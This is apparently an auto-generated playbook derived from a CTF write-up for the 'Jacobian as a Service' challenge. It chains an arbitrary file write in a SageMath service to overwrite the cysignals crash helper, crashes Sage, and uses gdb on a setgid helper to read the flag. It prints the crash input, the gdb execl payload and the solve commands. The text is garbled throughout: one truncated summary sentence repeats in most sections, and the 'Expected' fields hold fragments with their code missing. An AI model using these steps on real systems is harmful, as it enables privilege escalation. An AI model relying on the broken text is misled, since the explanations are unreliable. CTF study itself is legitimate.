# Jacobian as a Service

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FD710F7B9D20F92B`
> Repository: kristoferUA/COMPFEST-CTF-2026-writeups
> Original path: COMPFEST18-Jacobian-as-a-Service-writeup/README.md
> Source: https://github.com/kristoferUA/COMPFEST-CTF-2026-writeups/blob/6bc274fb4c306748a7500b39713e5304ea8d579e/COMPFEST18-Jacobian-as-a-Service-writeup/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

The important part of chall.py is: The bug report handler is even more interesting: So we get an arbitrary file write as the sage user. The Dockerfile also gives us the real target: and a setgid helper: The flag is readable by group target, and /home/ctf/tes runs with that group.

## Concept

The important part of chall.py is: The bug report handler is even more interesting: So we get an arbitrary file write as the sage user. The Dockerfile also gives us the real target: and a setgid helper: The flag is readable by group target, and /home/ctf/tes runs with that group.

## Objective

Reproduce the documented solution for Jacobian as a Service and recover the flag.

## Prerequisites

- Install: apt-get install -y ... gdb ...

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge summary
- Challenge summary (command 2)
- Challenge summary (command 3)
- The crash primitive

## Tools

netcat, python, gdb, file, docker, sage

## Phases

### analysis: Challenge summary

The important part of chall.py is: The bug report handler is even more interesting: So we get an arbitrary file write as the sage user. The Dockerfile also gives us the real target: and a setgid helper: The flag is readable by group target, and /home/ctf/tes runs with that group.

```python
p = int(input("Enter a prime number p: "))
F = GF(p)

R = F['x, y']; (x, y,) = R._first_ngens(2)
expression = input("Enter a polynomial expression : ")
allowed_chars = set("0123456789+-*/^xy ")
if (not set(expression).issubset(allowed_chars) or not set("xy").issubset(set(expression))):
    raise ValueError()
f = R(expression)

E = Jacobian(f)
print(E)
```

**Expected:** gives us the real target: and a setgid helper: The flag is readable by group target, and /home/ctf/tes runs with that group.

### analysis: Challenge summary (command 2)

The important part of chall.py is: The bug report handler is even more interesting: So we get an arbitrary file write as the sage user. The Dockerfile also gives us the real target: and a setgid helper: The flag is readable by group target, and /home/ctf/tes runs with that group.

```python
name = input("bug name: ")
description = input("description: ")
with open(name, "w") as report:
    report.write(description)
```

**Expected:** gives us the real target: and a setgid helper: The flag is readable by group target, and /home/ctf/tes runs with that group.

### analysis: Challenge summary (command 3)

The important part of chall.py is: The bug report handler is even more interesting: So we get an arbitrary file write as the sage user. The Dockerfile also gives us the real target: and a setgid helper: The flag is readable by group target, and /home/ctf/tes runs with that group.

Documented artifact:
ln -s "$sage_venv/bin/cysignals-CSI" /opt/ctf/cysignals-CSI

**Expected:** gives us the real target: and a setgid helper: The flag is readable by group target, and /home/ctf/tes runs with that group.

### analysis: The crash primitive

The polynomial filter looks restrictive, but it only checks two things: 1. every character must be from 0123456789+-*/^xy ; 2. both x and y must appear somewhere in the string. It does not require the polynomial to really depend on x or y. This expression passes the filter, but Sage simplifies it to a constant: Then Jacobian(f) reaches a buggy SageMath path and segfaults. The crash itself is useful because Sage uses cysignals, and cysignals tries to run the helper program cysignals-CSI while pri

**Expected:** 0*x+0*y+3

### analysis: Turning file write into code execution

The arbitrary file write can overwrite /opt/ctf/cysignals-CSI. This path is a symlink to the real cysignals-CSI binary inside the Sage venv, so after the overwrite the crash handler executes our shell script instead. The first idea is simple: but it runs as sage, not as target, so it cannot read the flag. The Dockerfile gives us a better primitive: and the helper binary does this: So /home/ctf/tes intentionally makes itself ptraceable and stops. Since it is setgid target, if we attach GDB to it

```bash
cat /home/ctf/flag.txt
```

**Expected:** gives us a better primitive: and the helper binary does this: So /home/ctf/tes intentionally makes itself ptraceable and stops.

### analysis: Turning file write into code execution (command 2)

The arbitrary file write can overwrite /opt/ctf/cysignals-CSI. This path is a symlink to the real cysignals-CSI binary inside the Sage venv, so after the overwrite the crash handler executes our shell script instead. The first idea is simple: but it runs as sage, not as target, so it cannot read the flag. The Dockerfile gives us a better primitive: and the helper binary does this: So /home/ctf/tes intentionally makes itself ptraceable and stops. Since it is setgid target, if we attach GDB to it

Documented artifact:
apt-get install -y ... gdb ...
setcap cap_sys_ptrace+ep /usr/bin/gdb

**Expected:** gives us a better primitive: and the helper binary does this: So /home/ctf/tes intentionally makes itself ptraceable and stops.

### analysis: Turning file write into code execution (command 3)

The arbitrary file write can overwrite /opt/ctf/cysignals-CSI. This path is a symlink to the real cysignals-CSI binary inside the Sage venv, so after the overwrite the crash handler executes our shell script instead. The first idea is simple: but it runs as sage, not as target, so it cannot read the flag. The Dockerfile gives us a better primitive: and the helper binary does this: So /home/ctf/tes intentionally makes itself ptraceable and stops. Since it is setgid target, if we attach GDB to it

```c
prctl(PR_SET_DUMPABLE, 1);
prctl(PR_SET_PTRACER, PR_SET_PTRACER_ANY);
raise(SIGSTOP);

for (;;)
    pause();
```

**Expected:** gives us a better primitive: and the helper binary does this: So /home/ctf/tes intentionally makes itself ptraceable and stops.

### analysis: Final payload

First, overwrite the crash helper through the bug report feature: Then trigger the Sage crash: The b pause and signal 0 part is needed because the helper raises SIGSTOP. Without clearing that signal, the function call from GDB may be abandoned before execl runs. The relevant output contains a lot of crash noise, but the flag appears in the middle: The later Unhandled SIGSEGV is expected. It is just the original Sage process dying after the exploit has already printed the flag.

**Expected:** 2
/opt/ctf/cysignals-CSI
/home/ctf/tes & p=$!; sleep 0.5; /usr/bin/gdb -q -nx -p $p -batch -ex 'b pause' -ex 'signal 0' -ex 'call (int)execl("/bin/cat","cat","/home/ctf/flag.txt",(char*)0)' 2>&1
...
1
11
0*x+0*y+3
...
process 217 is executing new program: /usr/bin/cat
<REDACTED_FLAG>

### analysis: Running it

The included solve.py only sends the payload. It does not contain the CTFd access token, so pass it manually when needed: For a local Docker run from the original challenge files:

```bash
python3 solve.py --host {target_ip} --port 30043 --token ''
```

### analysis: Running it (command 2)

The included solve.py only sends the payload. It does not contain the CTFd access token, so pass it manually when needed: For a local Docker run from the original challenge files:

```bash
cd challenge
./run.sh
python3 ../solve.py --host 127.0.0.1 --port 8080
```

## Source

- Repository: `kristoferUA/COMPFEST-CTF-2026-writeups`
- Path: `COMPFEST18-Jacobian-as-a-Service-writeup/README.md`
- Commit: `6bc274fb4c306748a7500b39713e5304ea8d579e`
- URL: https://github.com/kristoferUA/COMPFEST-CTF-2026-writeups/blob/6bc274fb4c306748a7500b39713e5304ea8d579e/COMPFEST18-Jacobian-as-a-Service-writeup/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
